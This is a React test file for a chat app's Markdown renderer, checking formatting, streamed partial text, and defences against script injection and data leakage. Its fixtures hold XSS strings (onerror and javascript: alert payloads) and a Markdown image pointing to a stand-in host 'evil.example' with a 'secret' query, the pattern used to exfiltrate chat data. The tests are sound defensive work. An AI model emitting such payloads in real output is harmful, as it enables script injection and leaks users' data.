import { render, screen } from "@testing-library/react";
import { describe, expect, it } from "vitest";

import { Markdown } from "../../../features/chat/components/Markdown";

describe("Markdown", () => {
  it("renders headings, GFM tables and highlighted code", () => {
    const { container } = render(
      <Markdown>
        {"## Title\n\n| A | B |\n|---|---|\n| 1 | 2 |\n\n```python\ndef f(): pass\n```"}
      </Markdown>,
    );
    expect(screen.getByRole("heading", { name: "Title" })).toBeInTheDocument();
    expect(screen.getByRole("cell", { name: "2" })).toBeInTheDocument();
    expect(container.querySelector(".hljs-keyword")).toHaveTextContent("def");
  });

  it("copes with the unfinished Markdown of a running stream", () => {
    render(<Markdown>{"Text **bo\n\n```pyth"}</Markdown>);
    expect(screen.getByText(/Text \*\*bo/)).toBeInTheDocument();
  });

  it("does not render raw HTML or script URLs", () => {
    const { container } = render(
      <Markdown>
        {'<img src=x onerror="alert(1)"><script>alert(1)</script>\n\n[bad](javascript:alert(1))'}
      </Markdown>,
    );
    expect(container.querySelector("script, img")).toBeNull();
    expect(screen.getByText("bad").getAttribute("href")).toBeFalsy();
  });

  it("never loads images, whose URLs could carry data to another server", () => {
    const { container } = render(
      <Markdown>
        {"![chart](https://evil.example/?q=secret) ![ref][r]\n\n[r]: https://evil.example/r.png"}
      </Markdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("evil.example");
    expect(container).toHaveTextContent("chart ref");
  });

  it("opens links in a new tab without access to this one", () => {
    render(<Markdown>[docs](https://example.com)</Markdown>);
    const link = screen.getByRole("link", { name: "docs" });
    expect(link).toHaveAttribute("target", "_blank");
    expect(link.getAttribute("rel")).toContain("noopener");
  });
});
